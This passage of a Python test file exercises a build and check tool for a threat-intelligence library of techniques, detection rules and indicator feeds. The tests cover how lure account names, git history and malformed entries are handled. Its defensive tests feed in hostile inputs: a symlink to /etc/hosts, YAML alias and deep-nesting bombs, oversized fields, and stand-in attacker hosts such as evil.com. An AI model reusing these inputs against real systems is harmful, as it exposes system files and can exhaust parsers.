                code, printed, files = self.built(cases)
                self.assertEqual(code, build.RULES_LEFT_OUT, printed)
                self.assertNotIn("techniques/hot-swap.html", files)
                self.assertIn("feed/all.json", files)

    def test_the_name_of_a_repository_only_warns_in_the_build(self):
        """Anybody can choose the name of a lure repository, so it must not take a page or a rule off the site."""
        path = self.root / "techniques/hot-swap.yaml"
        path.write_text(path.read_text(encoding="utf-8").replace("limits:\n", "limits:\n- It may use a zebra.\n"), encoding="utf-8")
        cases = self.cases("zebra")
        code, printed, files = self.built(cases)
        self.assertEqual(code, build.WARNED, printed)
        self.assertIn("hot-swap.yaml: [name] limits[1]: 'zebra' is an account", printed)
        self.assertIn("techniques/hot-swap.html", files)
        self.assertIn(b"some-owner/zebra", files["feed/indicators.csv"])
        for more in ((), ("--pull-request",)):    # a pull request is refused as before
            result = self.command("--cases", str(cases), *more)
            self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
            self.assertIn("hot-swap.yaml: [name] limits[1]: 'zebra'", result.stdout)

    def test_a_name_from_the_cases_keeps_a_rule(self):
        root, self.root = self.root, self.copy()
        cases = self.cases("PLANT")
        code, printed, files = self.built(cases)
        self.assertEqual(code, build.WARNED, printed)
        self.assertIn("rules/sample-rule.yml: [name]", printed)
        self.assertIn("rules/sample-rule.yml", files)
        self.assertEqual(self.command("--cases", str(cases)).returncode, 1)

    def say(self, text, path="techniques/hot-swap.yaml", old="limits:\n", new="limits:\n- {}\n"):
        path = self.root / path
        path.write_text(path.read_text(encoding="utf-8").replace(old, new.format(text), 1), encoding="utf-8")

    def test_a_caveat_or_a_source_in_a_shown_sentence_is_refused(self):
        self.say("The report does not say who did it, and it is not known.")
        self.assertEqual(check.run(self.root)[0], [])
        for text in ("Somebody reports that it happened.", "Who did it is not known.", "It is not malicious for that reason alone.", "The case did not look."):
            with self.subTest(text):
                path = self.root / "techniques/hot-swap.yaml"
                before = path.read_text(encoding="utf-8")
                self.say(text, old="variants:\n", new="variants:\n- {}\n")
                self.assertIn("hot-swap.yaml: [wording] variants[1]", "\n".join(check.run(self.root)[0]))
                path.write_text(before, encoding="utf-8")

    def commit(self, day, place=None):
        """The library, or the cases, as they are now, committed on a day long before or after the first commit of the cases, or at a time of it."""
        git = ["git", "-C", str(place or self.root), "-c", "user.name=t", "-c", "user.email=t@example.org", "-c", "commit.gpgsign=false"]
        for command in (["init", "-q"], ["add", "-A"], ["commit", "-qm", "x", "--allow-empty"]):
            subprocess.run(git + command, check=True, capture_output=True, env={**os.environ, "GIT_COMMITTER_DATE": day if "T" in day else f"{day}T00:00:00Z"})

    def git(self, place, *args):
        env = {**os.environ, "GIT_COMMITTER_DATE": "2090-06-01T00:00:00Z"}
        subprocess.run(["git", "-C", str(place), "-c", "user.name=t", "-c", "user.email=t@example.org", "-c", "commit.gpgsign=false", *args],
                       check=True, capture_output=True, env=env)

    def is_out(self, cases, name="techniques/hot-swap.html"):
        code, printed, files = self.built(cases)
        self.assertEqual(name not in files, code == build.RULES_LEFT_OUT, printed)
        self.assertIn("[name]", printed)
        self.assertIn("feed/indicators.csv", files)
        return name not in files

    def test_an_owner_in_the_cases_leaves_a_new_text_out_for_good(self):
        """An owner may be a victim. The entry stays out in every later build, until the name is gone."""
        cases = self.cases("thing", owner="zebra")
        self.commit("2020-01-01")
        self.assertEqual(self.built(cases)[0], 0)
        self.say("Seen with Zebra here.")
        self.assertTrue(self.is_out(cases))    # not committed
        self.commit("2090-01-01")
        self.assertTrue(self.is_out(cases))
        self.say("Another line.", "techniques/star-stuffing.yaml")
        self.commit("2090-01-02")
        self.say("Another line.")
        self.commit("2090-01-03")
        self.assertTrue(self.is_out(cases))
        self.assertEqual(self.command("--cases", str(cases)).returncode, 1)

    def add_owner(self, cases, name, day):
        path = cases / "cases/weex-mcp-unclaimed-name/indicators.csv"
        path.write_text(path.read_text() + f"publisher_account,github.com/{name},,operator,role,words,,2026-12-01,,,\n")
        self.commit(day, cases)

    def test_a_draft_from_just_before_the_case_leaves_the_entry_out(self):
        """A commit can be made before the cases have the owner and reach the main branch after it."""
        for draft, out in (("2090-01-02T11:00:00Z", True), ("2089-12-31T12:00:00Z", False)):
            with self.subTest(draft):
                shutil.rmtree(self.tmp / "cases-repo", ignore_errors=True)
                shutil.rmtree(self.root / ".git", ignore_errors=True)
                self.say("Seen with a zebra.") if out else None
                self.commit(draft)
                cases = self.cases("thing")
                self.add_owner(cases, "zebra", "2090-01-02T12:00:00Z")
                found = check.findings(self.root, cases)
                self.assertEqual(("hot-swap.yaml" in found.entries, bool(found.warnings)), (out, not out))

    def test_a_draft_counts_from_its_merge(self):
        self.commit("2020-01-01")
        self.git(self.root, "checkout", "-qb", "side")
        self.say("Seen with a zebra.")
        self.commit("2020-01-02")
        cases = self.cases("thing", owner="zebra")
        self.git(self.root, "checkout", "-q", "-")
        self.git(self.root, "merge", "-q", "--no-ff", "-m", "x", "side")
        self.assertIn("hot-swap.yaml", check.findings(self.root, cases).entries)

    def test_a_side_branch_of_the_cases_hides_no_owner(self):
        cases = self.cases("thing")
        self.git(cases, "branch", "side")
        self.add_owner(cases, "zebra", "2090-01-01")
        self.git(cases, "checkout", "-q", "side")
        (cases / "README.md").write_text("y")
        self.commit("2090-01-05", cases)
        self.git(cases, "checkout", "-q", "-")
        self.git(cases, "merge", "-q", "--no-ff", "-m", "x", "side")
        self.say("Seen with a zebra.")
        self.commit("2090-01-10")
        self.assertIn("hot-swap.yaml", check.findings(self.root, cases).entries)

    def test_a_version_that_could_not_be_read_ends_the_time_of_a_name(self):
        path = self.root / "techniques/hot-swap.yaml"
        self.say("Seen with a zebra.")
        text = path.read_text(encoding="utf-8")
        self.commit("2020-01-01")
        path.write_text("[")
        self.commit("2020-01-02")
        cases = self.cases("thing", owner="zebra")
        path.write_text(text, encoding="utf-8")
        self.commit("2090-01-01")
        self.assertIn("hot-swap.yaml", check.findings(self.root, cases).entries)

    def test_an_owner_who_takes_a_word_of_a_page_only_warns(self):
        """A stranger chooses the name of an account, so it must not take off a page that held the word before."""
        self.say("It may use a zebra.")
        self.commit("2020-01-01")
        cases = self.cases("thing", owner="zebra")
        self.assertFalse(self.is_out(cases))
        self.say("Another line.")
        self.commit("2090-01-01")
        self.assertFalse(self.is_out(cases))
        self.assertEqual(self.command("--cases", str(cases), "--pull-request").returncode, 1)
        self.say("No such animal.", old="It may use a zebra.", new="{}")
        self.commit("2090-01-02")
        self.assertEqual(self.built(cases)[0], 0)
        self.say("It may use a zebra.")    # the word comes back when the cases have the owner
        self.commit("2090-01-03")
        self.assertTrue(self.is_out(cases))

    def test_a_new_owner_beside_an_old_word_leaves_the_entry_out(self):
        self.say("It may use a zebra.")
        self.commit("2020-01-01")
        cases = self.cases("thing", owner="zebra")
        path = cases / "cases/weex-mcp-unclaimed-name/indicators.csv"
        path.write_text(path.read_text() + "email,okapi@example.org,lure_commit_author,operator,role,words,,2026-12-01,,,\n"
                        "publisher_account,github.com/okapi,,operator,role,words,,2026-12-01,,,\n")
        self.commit("2089-01-01", cases)
        self.say("Seen with a zebra and okapi.")
        self.commit("2090-01-01")
        found = check.findings(self.root, cases)
        self.assertEqual(found.entries, {"hot-swap.yaml": ["[name] limits[1]: 'okapi' is an account, repository or person name"]})
        self.assertIn("okapi@example.org", check.Listed(cases).owners)

    def test_without_the_history_an_owner_leaves_the_entry_out(self):
        self.say("It may use a zebra.")
        cases = self.cases("thing", owner="zebra")
        self.assertTrue(self.is_out(cases))
        self.commit("2020-01-01")
        self.assertFalse(self.is_out(cases))
        self.commit("2080-01-01", cases)
        subprocess.run(["git", "clone", "-q", "--depth", "1", f"file://{cases}", str(self.tmp / "shallow-cases")], check=True)
        self.assertIn("hot-swap.yaml", check.findings(self.root, self.tmp / "shallow-cases").entries)
        self.commit("2020-01-02")
        whole, self.root = self.root, self.tmp / "shallow"
        subprocess.run(["git", "clone", "-q", "--depth", "1", f"file://{whole}", str(self.root)], check=True)
        self.assertTrue(self.is_out(cases))

    def test_an_owner_in_a_rule(self):
        self.root = self.copy()
        self.commit("2020-01-01")
        cases = self.cases("thing", owner="PLANT")
        self.assertFalse(self.is_out(cases, "rules/sample-rule.yml"))
        self.say("- 'other'\n            - 'by PLANT'", "rules/sample-rule.yml", "- 'PLANT'", "{}")
        self.commit("2090-01-01")
        self.assertFalse(self.is_out(cases, "rules/sample-rule.yml"))
        path = cases / "cases/weex-mcp-unclaimed-name/indicators.csv"
        path.write_text(path.read_text().replace("/PLANT/", "/okapi/"))
        self.commit("2090-01-01", cases)
        self.say("By okapi.", "rules/sample-rule.yml", "A line for the tests.", "{}")
        self.commit("2090-01-02")
        self.assertIn("sample-rule.yml", check.findings(self.root, cases).rules)

    def test_a_name_in_the_private_notes_still_leaves_the_entry_out(self):
        (self.root / "internal").mkdir()
        (self.root / "internal/names.txt").write_text("zebra\n")
        path = self.root / "techniques/hot-swap.yaml"
        path.write_text(path.read_text(encoding="utf-8").replace("limits:\n", "limits:\n- It may use a zebra.\n"), encoding="utf-8")
        code, printed, files = self.built(self.cases("zebra"))
        self.assertEqual(code, build.RULES_LEFT_OUT, printed)
        self.assertNotIn("techniques/hot-swap.html", files)

    def test_a_live_host_beside_a_name_from_the_cases_leaves_the_entry_out(self):
        path = self.root / "techniques/hot-swap.yaml"
        path.write_text(path.read_text(encoding="utf-8").replace("limits:\n", "limits:\n- A zebra at bad-host.cc now.\n"), encoding="utf-8")
        cases = self.cases("zebra")
        code, printed, files = self.built(cases)
        self.assertEqual(code, build.RULES_LEFT_OUT, printed)
        self.assertNotIn("techniques/hot-swap.html", files)
        self.assertIn(b"some-owner/zebra", files["feed/indicators.csv"])
        entries = json.loads(files["entries.json"])["entries"]
        self.assertEqual(len(entries), len(library.load(ROOT)[2]) - 1)
        self.assertNotIn("hot-swap", {key for x in entries for key in x["related"]})
        for name, data in files.items():
            self.assertNotIn(b"hot-swap", data, name)

    def test_related_in_one_direction_drops_no_entry(self):
        cases = self.cases("thing")
        for key, related in (("hot-swap", []), ("star-stuffing", ["hot-swap"])):
            path = self.root / f"techniques/{key}.yaml"
            path.write_text(yaml.safe_dump({**library.read_yaml(path), "related": related}, sort_keys=False), encoding="utf-8")
        test_rules.mutual(self.root)    # what the other entries had with these two
        path = self.root / "techniques/star-stuffing.yaml"
        path.write_text(yaml.safe_dump({**library.read_yaml(path), "related": ["hot-swap"]}, sort_keys=False), encoding="utf-8")
        code, printed, files = self.built(cases)
        self.assertEqual(code, build.WARNED, printed)
        self.assertIn("[related] star-stuffing.yaml names 'hot-swap', and hot-swap.yaml does not name 'star-stuffing'", printed)
        self.assertIn("techniques/star-stuffing.html", files)
        self.assertIn("techniques/hot-swap.html", files)
        self.assertEqual(self.command().returncode, 1)
        self.assertEqual(self.command("--left-out").returncode, 0)

    def test_a_bad_entry_changes_nothing_in_the_feeds_and_rules(self):
        cases = self.cases("thing")
        code, printed, clean = self.built(cases)
        self.assertEqual(code, 0, printed)
        entry = fill(library.read_yaml(TEMPLATE))
        entry["summary"] = f"See {CANARY}."
        rule = {"name": "canary-rule", "about": "A sentence."}
        text = lambda **more: yaml.safe_dump({**entry, **more})
        path, link = self.root / f"techniques/{SAMPLE}.yaml", self.root / "techniques/link.yaml"
        (self.root / "rules/canary-rule.yml").write_text(test_rules.RULE.replace("11111111", "22222222"))
        for label, data in {"broken": "a: [", "address": text(name="See evil.com"), "rule": text(rules=[rule]), "case claimed": text(evidence_level="followed"),
                            "alias": "a: &a [x]\nb: *a\n", "other id": text(id="hot-swap"), "relation": text(related=["no-such-entry"]), "draft": text(status="draft"),
                            "unreadable address": text(references=[{**entry["references"][0], "url": "https://evil[.]example/a"}]), "long id": text(id="a" * 900),
                            "field with a number and a text as names": text(aliases=[{1: "a", "b": "c"}]), "bytes": text(aliases=[b"a"]),
                            "very long number": text().replace(f"id: {SAMPLE}", "id: 0x" + "f" * 4000), "deep": "a: " + "[" * 30000, "large": text() + "#" * 40000}.items():
            with self.subTest(label):
                path.write_text(data)
                link.unlink(missing_ok=True)
                link.symlink_to(path)
                code, printed, files = self.built(cases)
                self.assertEqual(code, build.RULES_LEFT_OUT, printed)
                self.assertIn(f"{SAMPLE}.yaml: ", printed)
                self.assertEqual(files, clean)

    def test_the_feeds_go_out_with_one_entry_left_and_nothing_without_any(self):
        """No page at all means that the check or its settings are broken, so the last good website stays."""
        cases = self.cases("thing")
        clean = self.built(cases)[2]
        first, *others = sorted((self.root / "techniques").iterdir())
        texts = {path: path.read_text(encoding="utf-8") for path in others}
        for path in others:
            path.write_text("[")
        code, _, files = self.built(cases)
        self.assertEqual(code, build.RULES_LEFT_OUT)
        data = lambda files: {k: v for k, v in files.items() if k.startswith("feed/") and not k.endswith(".html")}
        self.assertEqual(data(files), data(clean))
        self.assertEqual([k for k in files if k.startswith("techniques/")], [f"techniques/{first.stem}.html"])
        text = first.read_text(encoding="utf-8")
        first.write_text("[")
        code, printed, files = self.built(cases)
        self.assertEqual((code, files), (1, {}))
        self.assertIn("no technique would have a page", printed)
        first.write_text(text, encoding="utf-8")
        with mock.patch.object(check, "evidence_problems", side_effect=NameError("x")):
            code, printed, files = self.built(cases)
        self.assertEqual((code, files), (1, {}))
        self.assertIn("NameError: could not be checked", printed)
        real = check.evidence_problems
        with mock.patch.object(check, "evidence_problems", side_effect=lambda entry: {}["x"] if entry["id"] == first.stem else real(entry)):
            for path, text in texts.items():
                path.write_text(text, encoding="utf-8")
            code, printed, files = self.built(cases)    # the check of one entry failed, and the others are in order
        self.assertEqual((code, files), (1, {}))
        self.assertIn("KeyError: could not be checked", printed)

    def test_a_link_in_the_site_folder_stops_the_build(self):
        icon = self.root / "site/icon.svg"
        icon.unlink()
        icon.symlink_to("/etc/hosts")
        code, printed, files = self.built(self.cases("thing"))
        self.assertEqual((code, files), (1, {}))
        self.assertIn("[file] site/ holds a link", printed)


# Only the set-up of the other tests is wanted here, not a second run of them.
for _here, _base in ((Boundary, test_feed.FeedTest), (LeftOut, test_rules.Rules)):
    for _name in [n for n in dir(_base) if n.startswith("test_")]:
        setattr(_here, _name, None)
del _here, _base    # or they would be found as test classes once more


if __name__ == "__main__":
    unittest.main()
